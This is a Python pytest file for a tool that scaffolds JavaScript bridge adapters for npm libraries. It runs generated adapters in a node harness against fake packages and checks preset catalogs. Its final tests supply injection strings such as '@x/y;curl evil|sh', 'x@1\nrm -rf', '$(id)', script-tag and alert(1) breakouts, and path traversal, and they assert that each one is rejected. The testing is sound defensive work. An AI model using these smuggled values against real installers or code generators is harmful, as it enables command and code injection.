"""Generated bridge adapters, executed in node next to the shipped scripts (#70, #71).

The npm libraries are stand-ins, so nothing is downloaded. The Chart.js one follows chart.js 4.6.4.
"""

from __future__ import annotations

import ast
import json
import re
import shutil
import subprocess
from importlib.resources import files
from pathlib import Path

import pytest

from ux_channel.bridge.bridge_preset_gen import (
    create_bridge_preset,
    list_known_presets,
    resolve_preset_spec,
)
from ux_channel.bridge.bridge_scaffold import (
    _WIDGETS_JS_PACKAGES,
    _shipped_script,
    add_contract_method,
    create_bridge_package,
    render_adapter_js,
    render_python_snippet,
    sync_register_py_methods,
)
from ux_channel.devtools.errors import DxUsageError, DxValidationError
from ux_channel.scaffold import ScaffoldOptions, create_app

_STATIC = Path(str(files("ux_channel"))) / "static"
_DOCS = Path(__file__).parents[2] / "docs"

# Loads the channel scripts, then the generated adapters, then applies the ops to one host.
_HARNESS = """
import { readFileSync } from "node:fs";
import { pathToFileURL } from "node:url";
import vm from "node:vm";

const { scripts, adapters, ops } = JSON.parse(process.argv[2]);
const el = (tag) => ({
  tagName: String(tag).toUpperCase(), style: {}, dataset: {}, children: [],
  appendChild(c) { this.children.push(c); c.parent = this; return c; },
  setAttribute() {}, cloneNode() { return this; },
  remove() { this.parent.children = this.parent.children.filter((c) => c !== this); },
});
globalThis.document = {
  createElement: el, head: el(),
  getElementById: () => null, querySelector: () => null, querySelectorAll: () => [],
};
globalThis.calls = [];
const problems = [];
console.warn = console.error = (...args) => problems.push(args.join(" "));
const registered = [];
let from = "";
const load = (path) => { from = path; vm.runInThisContext(readFileSync(path, "utf8"), path); };
load(scripts[0]);
const bridge = globalThis.uxBridge;
const register = bridge.register;
bridge.register = (name, adapter) => { registered.push([name, from]); register(name, adapter); };
scripts.slice(1).forEach(load);
for (const path of adapters) { from = path; await import(pathToFileURL(path)); }
const host = el("div");
for (const op of ops) await bridge.apply({ id: "w", _el: host, ...op });
const left = host.children.length;
process.stdout.write(JSON.stringify({ registered, calls: globalThis.calls, problems, left }));
"""

_LIB = """class Lib {
  constructor(root, props) { calls.push(["new", root.className, props]); }
  update(props) { calls.push(["update", props]); }
  ping(n) { calls.push(["ping", n]); }
  destroy() { calls.push(["destroy"]); }
}
"""
# As upstream: no error is thrown for a non-canvas, it logs one and never draws.
_CHART = """class Lib {
  constructor(item, config) {
    this.canvas = item.tagName === "CANVAS";
    if (!this.canvas) console.error("Failed to create chart: can't acquire context");
    this.config = { type: config.type };
    this.data = config.data;
    this.options = config.options;
    this.draw("new");
    calls.push(["box", item.parent.style.cssText]); // the real one sizes itself to this box
  }
  draw(op) { if (this.canvas) calls.push([op, this.config.type, this.data, this.options]); }
  update() { this.draw("update"); }
  reset() { this.draw("reset"); }
  resize(w, h) { calls.push(["resize", w, h]); }
  destroy() { calls.push(["destroy"]); }
}
"""
_ONE_OF_EACH = [["new", "ux-bridge-root", {"a": 1}], ["update", {"a": 2}], ["ping", 3], ["destroy"]]


def _install(root: Path, npm: str) -> None:
    """A fake npm package. chart.js has a default export only at ``chart.js/auto``, as upstream."""
    pkg = root / "node_modules" / npm
    pkg.mkdir(parents=True)
    lib = _CHART if npm == "chart.js" else _LIB
    exports = {".": "./index.js", "./auto": "./auto.js"}
    (pkg / "package.json").write_text(json.dumps({"name": npm, "type": "module", "exports": exports}))
    (pkg / "auto.js").write_text(lib + "export default Lib;")
    index = "export { Lib as Chart };" if npm == "chart.js" else "export default Lib;"
    (pkg / "index.js").write_text(lib + index)


def _ops(package: str, props: dict, update: dict, *calls: tuple) -> list[dict]:
    return [
        {"op": "bridge.mount", "package": package, "props": props},
        {"op": "bridge.update", "props": update},
        *({"op": "bridge.call", "method": m, "args": args} for m, *args in calls),
        {"op": "bridge.destroy"},
    ]


def _run(root: Path, ops: list[dict]) -> dict:
    node = shutil.which("node")
    if not node:
        pytest.skip("node is not installed")
    harness = root / "harness.mjs"
    harness.write_text(_HARNESS, encoding="utf-8")
    spec = {
        "scripts": [
            str(_STATIC / "ux-bridge.js"),
            *(str(_STATIC / "adapters" / f"{n}.js") for n in ("builtins", "widgets", "sparkline")),
        ],
        "adapters": sorted(str(p) for p in root.glob("*/ux-bridge-*.js")),
        "ops": ops,
    }
    proc = subprocess.run(
        [node, str(harness), json.dumps(spec)],
        capture_output=True, text=True, encoding="utf-8", check=False,
    )
    assert proc.returncode == 0, proc.stderr
    return json.loads(proc.stdout)


@pytest.mark.parametrize(
    ("npm", "name", "version"),
    [
        ("my-lib", "my-lib", "*"),
        ("@acme/widget", "@acme/widget", "*"),
        ("@acme/widget/auto@^1.2.0", "@acme/widget", "^1.2.0"),
        ("my-lib@>=4", "my-lib", ">=4"),
    ],
)
def test_generated_adapter_drives_its_npm_library(tmp_path, npm, name, version):
    _install(tmp_path, name)
    root = create_bridge_preset(tmp_path, "mine", npm=npm, methods=("update", "destroy", "ping"))

    out = _run(tmp_path, _ops("mine", {"a": 1}, {"a": 2}, ("ping", 3)))

    assert (out["calls"], out["problems"]) == (_ONE_OF_EACH, [])
    assert json.loads((root / "package.json").read_text())["peerDependencies"] == {name: version}


def test_chartjs_preset_draws_updates_and_cleans_up(tmp_path):
    _install(tmp_path, "chart.js")
    create_bridge_preset(tmp_path, "chartjs")
    data = {"labels": ["a"], "datasets": [{"data": [1]}]}
    more = [{"data": [2]}]
    title = {"plugins": {"title": {"display": True, "text": "T"}}}

    ops = _ops("chart.js", {**data, "title": "T"}, {"type": "line", "datasets": more}, ("reset",), ("resize", 4, 3))
    ops.insert(2, {"op": "bridge.update", "replace": True, "props": {"data": data}})
    out = _run(tmp_path, ops)

    assert out["calls"] == [
        ["new", "bar", data, title],
        ["box", "position:relative;height:100%"],
        ["update", "line", {"labels": ["a"], "datasets": more}, title],
        ["update", "bar", data, {}],
        ["reset", "bar", data, {}],
        ["resize", 4, 3],
        ["destroy"],
    ]
    assert (out["problems"], out["left"]) == ([], 0)
    assert set(resolve_preset_spec("chartjs")["methods"]) == {"update", "destroy", "reset", "resize"}


def test_every_catalog_preset_has_one_adapter(tmp_path):
    presets = list_known_presets()
    _install(tmp_path, "chart.js")
    for row in presets:
        create_bridge_preset(tmp_path, row["key"])
    # The npm name of a widget whose catalog key differs must not shadow it either.
    create_bridge_preset(tmp_path, "lottie-web", npm="lottie-web")

    names = [name for name, _script in _run(tmp_path, [])["registered"]]
    assert sorted(names) == sorted(set(names)), "a generated adapter replaced a shipped one"
    assert {row["package"] for row in presets} <= set(names)


def test_shipped_keys_are_the_ones_the_scripts_register(tmp_path):
    registered = _run(tmp_path, [])["registered"]
    for name, script in registered:
        assert _shipped_script(name) == f"/ux-channel/static/adapters/{Path(script).name}"
    assert _WIDGETS_JS_PACKAGES.keys() <= {name for name, _script in registered}


@pytest.mark.parametrize("key", [row["key"] for row in list_known_presets()])
def test_every_file_a_preset_names_exists(tmp_path, key):
    root = create_bridge_preset(tmp_path, key)
    package = json.loads((root / "package.json").read_text(encoding="utf-8"))
    named = {package.get("main", "README.md"), *package["files"]}
    for path in root.iterdir():
        text = path.read_text(encoding="utf-8")
        named |= set(re.findall(r"ux-bridge-[\w-]+\.js", text))
        for script in re.findall(r"/ux-channel/static/([\w/-]+\.js)", text):
            assert (_STATIC / script).is_file(), script
        for doc in re.findall(r"docs/([\w/]+\.md)", text):
            assert (_DOCS / doc).is_file(), doc
    assert named <= {p.name for p in root.iterdir()}


def test_create_app_widget_preset_ships_no_adapter_and_names_widgets_js(tmp_path):
    root = create_app(ScaffoldOptions("app", dest=tmp_path / "app", bridges=["leaflet"]))
    assert not list(root.rglob("ux-bridge-*.js"))
    readme = (root / "bridges" / "leaflet" / "README.md").read_text(encoding="utf-8")
    assert "adapters/widgets.js" in readme
    assert "ux-bridge-leaflet.js" not in readme


@pytest.mark.parametrize("key", [row["key"] for row in list_known_presets() if row["npm"]])
def test_peer_range_is_one_major_and_contains_the_cdn_version(tmp_path, key):
    root = create_bridge_preset(tmp_path, key)
    ((npm, peer),) = json.loads((root / "package.json").read_text())["peerDependencies"].items()
    assert re.fullmatch(r"\^[1-9]\d*\.\d+\.\d+", peer)
    lowest = [int(n) for n in peer[1:].split(".")]

    widgets_js = (_STATIC / "adapters" / "widgets.js").read_text(encoding="utf-8")
    urls = [u for u in re.findall(r'"(https://[^"]+)"', widgets_js) if f"/{npm}" in u]
    assert bool(urls) == (npm in _WIDGETS_JS_PACKAGES)
    for url in urls:
        cdn = [int(n) for n in re.search(rf"/{npm}[@/](\d+(?:\.\d+)*)", url)[1].split(".")]
        assert cdn[0] == lowest[0], url
        assert len(cdn) == 3 and cdn >= lowest, url


@pytest.mark.parametrize("name", ["3d-force-graph", "class", "nul"])
def test_awkward_names_generate_importable_python(tmp_path, name):
    root = create_bridge_preset(tmp_path, name, npm="my-lib", methods=("import", "class"))
    assert root.name.startswith("pkg_")
    for path in root.glob("*.py"):
        ast.parse(path.read_text(encoding="utf-8"))


@pytest.mark.parametrize(
    ("name", "option"),
    [
        ("leaflet", {"npm": "my-fork"}),
        ("leaflet", {"npm_import": "my-fork"}),
        ("leaflet", {"global_name": "L2"}),
        ("confetti", {"global_name": "C"}),
        ("sparkline", {"npm": "sparkline"}),
    ],
)
def test_options_a_shipped_adapter_ignores_are_refused(tmp_path, name, option):
    with pytest.raises(DxUsageError) as exc:
        create_bridge_preset(tmp_path / "out", name, **option)
    assert exc.value.code == "bridge.shipped_options"
    assert not (tmp_path / "out").exists()


def test_shipped_widget_accepts_a_version_of_its_library(tmp_path):
    root = create_bridge_preset(tmp_path, "leaflet", npm="leaflet@1.9.4")
    assert json.loads((root / "package.json").read_text())["peerDependencies"] == {"leaflet": "1.9.4"}


def test_contract_method_names_cannot_inject_code(tmp_path):
    root = create_bridge_preset(tmp_path, "my-lib", npm="my-lib")
    register = (root / "register.py").read_text(encoding="utf-8")
    evil = 'x",); print("PWNED"); ("y'
    contract = json.loads((root / "contract.json").read_text(encoding="utf-8"))
    contract["methods"][evil] = {"name": evil}
    (root / "contract.json").write_text(json.dumps(contract), encoding="utf-8")

    for write in (
        lambda: add_contract_method("my-lib", "ping", contract_path=root / "contract.json"),
        lambda: sync_register_py_methods(root, [evil]),
        lambda: render_python_snippet("my-lib", [evil]),
    ):
        with pytest.raises(DxValidationError) as exc:
            write()
        assert exc.value.code == "bridge.unsafe_name"
    assert (root / "register.py").read_text(encoding="utf-8") == register


_EVIL_NPM = (
    "@x/y;curl evil|sh", "@x/y@1;curl evil|sh", "x@1</script>", "x@1\nrm -rf", "x@$(id)", "x@`id`", 'x@1"',
    "@x", "x@", "x/../../y", "-g",
)


@pytest.mark.parametrize("evil", _EVIL_NPM)
def test_the_whole_npm_value_is_checked_before_any_file(tmp_path, evil):
    with pytest.raises(DxValidationError) as exc:
        create_bridge_preset(tmp_path / "out", "my-lib", npm=evil)
    assert exc.value.code == "bridge.unsafe_name"
    with pytest.raises(DxValidationError):
        create_bridge_package(tmp_path / "out", "my-lib", npm_dep=evil)
    assert not (tmp_path / "out").exists()


def test_global_name_must_be_an_identifier(tmp_path):
    for name in ("$", "My.Lib.$X"):
        assert f"globalThis.{name})" in render_adapter_js("my-lib", methods=(), global_name=name)
    with pytest.raises(DxValidationError):
        create_bridge_package(tmp_path / "out", "my-lib", global_name="3x")


_EVIL = ('x"; alert(1); "', "x */ alert(1) /*", "x\\", "x\nalert(1)", 'x"""\nimport os\n"""', "x</script>")


@pytest.mark.parametrize("evil", _EVIL)
@pytest.mark.parametrize("field", ["package", "methods", "npm_import", "global_name", "npm_dep"])
def test_names_cannot_inject_code(tmp_path, field, evil):
    args = {"package": "my-lib", "methods": ("update",)}
    args[field] = (evil,) if field == "methods" else evil
    with pytest.raises(DxValidationError) as exc:
        create_bridge_package(tmp_path / "out", force=True, **args)
    assert exc.value.code == "bridge.unsafe_name"
    assert not (tmp_path / "out").exists()
    if field != "npm_dep":  # the two below do not take an npm_dep
        with pytest.raises(DxValidationError):
            render_adapter_js(**args)
        name = args.pop("package")
        with pytest.raises(DxValidationError):
            resolve_preset_spec(name, npm="my-lib", **args)